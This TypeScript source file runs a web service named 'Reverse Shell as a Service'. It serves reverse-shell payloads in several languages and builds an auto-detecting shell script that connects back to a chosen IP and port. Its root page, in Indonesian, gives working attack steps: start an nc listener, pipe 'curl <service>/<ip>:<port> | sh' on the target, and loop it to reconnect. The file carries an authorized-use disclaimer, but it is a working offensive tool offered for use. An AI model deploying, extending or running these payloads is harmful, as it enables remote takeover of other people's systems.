import { Hono } from 'hono';
import { payloads, render, byId, languages } from './payloads';

const app = new Hono();

const DEFAULT_IP = '10.10.10.10';
const DEFAULT_PORT = '4444';

function parseHostPort(raw: string): { ip: string; port: string } | null {
  // /10.10.10.10:1337  |  /my.domain:1337  |  /my.domain  (port default)
  const m = raw.match(/^(?:\[?([\w.\-]+)\]?)?(?::(\d{1,5}))?$/);
  if (!m || (!m[1] && !m[2])) return null;
  const ip = m[1] ?? DEFAULT_IP;
  let port = m[2] ?? DEFAULT_PORT;
  const n = Number(port);
  if (!Number.isInteger(n) || n < 1 || n > 65535) port = DEFAULT_PORT;
  return { ip, port };
}

/** Auto-detect script, mirroring the behaviour of the original project. */
function autoDetectScript(ip: string, port: string): string {
  const py2 = render(byId('python2-tcp')!.template, ip, port);
  const py3 = render(byId('python3-tcp')!.template, ip, port);
  const perl = render(byId('perl-tcp')!.template, ip, port);
  const nc = render(byId('nc-fifo')!.template, ip, port);
  const ncat = render(byId('ncat-e')!.template, ip, port);
  const socat = render(byId('socat-tty')!.template, ip, port);
  const ruby = render(byId('ruby-tcp')!.template, ip, port);
  const php = render(byId('php-tcp')!.template, ip, port);

  return `#!/bin/sh
# Reverse Shell as a Service (Hono + Bun edition)
# Auto-detects available software on the target and runs an appropriate payload.
# Listener on your machine:  nc -l ${port}

IP="${ip}"
PORT="${port}"

if command -v python3 > /dev/null 2>&1; then
  ${py3}
elif command -v python > /dev/null 2>&1; then
  ${py2}
elif command -v perl > /dev/null 2>&1; then
  ${perl}
elif command -v ncat > /dev/null 2>&1; then
  ${ncat}
elif command -v socat > /dev/null 2>&1; then
  ${socat}
elif command -v nc > /dev/null 2>&1; then
  ${nc}
elif command -v ruby > /dev/null 2>&1; then
  ${ruby}
elif command -v php > /dev/null 2>&1; then
  ${php}
else
  echo "No supported payload interpreter found on this target." >&2
  exit 1
fi
`;
}

// ── Root: panduan 3 tahap (seperti repo asli) ─────────────────────────────
app.get('/', (c) => {
  return c.text(
    `Reverse Shell as a Service (Hono + Bun edition)

Hanya untuk penetration testing yang sah, CTF, dan edukasi keamanan
pada sistem yang Anda miliki atau punya izin.

  1. Buka listener di mesin Anda:

     nc -l ${DEFAULT_PORT}

  2. Di target (authorized), eksekusi output service ini:

     curl ${new URL(c.req.url).origin}/${DEFAULT_IP}:${DEFAULT_PORT} | sh

  3. Shell akan connect back ke listener Anda. Auto-reconnect:

     while true; do curl ${new URL(c.req.url).origin}/${DEFAULT_IP}:${DEFAULT_PORT} | sh; sleep 5; done

Endpoint lain:
  /payload/:id?ip=&port=   payload mentah satu bahasa (mis. /payload/python3-tcp)
  /api/payloads?ip=&port=  semua payload dalam JSON
  /health                  health check

Payload tersedia dalam ${languages().length} bahasa: ${languages().join(', ')}
`,
    200,
    { 'Content-Type': 'text/plain; charset=utf-8' },
  );
});

// ── JSON API ──────────────────────────────────────────────────────────────
app.get('/api/payloads', (c) => {
  const ip = c.req.query('ip') || DEFAULT_IP;
  const port = c.req.query('port') || DEFAULT_PORT;
  const lang = c.req.query('lang');
  const list = payloads
    .filter((x) => !lang || x.language === lang)
    .map((x) => ({
      id: x.id,
      name: x.name,
      language: x.language,
      interpreter: x.interpreter,
      note: x.note,
      payload: render(x.template, ip, port),
    }));
  return c.json({
    description:
      'Reverse Shell as a Service — for authorized penetration testing, CTFs and security education only.',
    ip,
    port,
    languages: languages().filter((l) => !lang || l === lang),
    count: list.length,
    payloads: list,
  });
});

// ── Raw payload endpoint ──────────────────────────────────────────────────
app.get('/payload/:id', (c) => {
  const item = byId(c.req.param('id'));
  if (!item) return c.json({ error: 'payload not found' }, 404);
  const ip = c.req.query('ip') || DEFAULT_IP;
  const port = c.req.query('port') || DEFAULT_PORT;
  return c.text(render(item.template, ip, port) + '\n');
});

app.get('/health', (c) => c.text('ok'));

// curl https://your-worker.workers.dev/10.10.10.10:1337 | sh
app.get('/:hostPort', (c) => {
  const parsed = parseHostPort(c.req.param('hostPort'));
  if (!parsed) return c.json({ error: 'bad address. use /<ip>:<port>' }, 404);
  return c.text(autoDetectScript(parsed.ip, parsed.port), 200, {
    'Content-Type': 'text/plain; charset=utf-8',
  });
});

export default app;
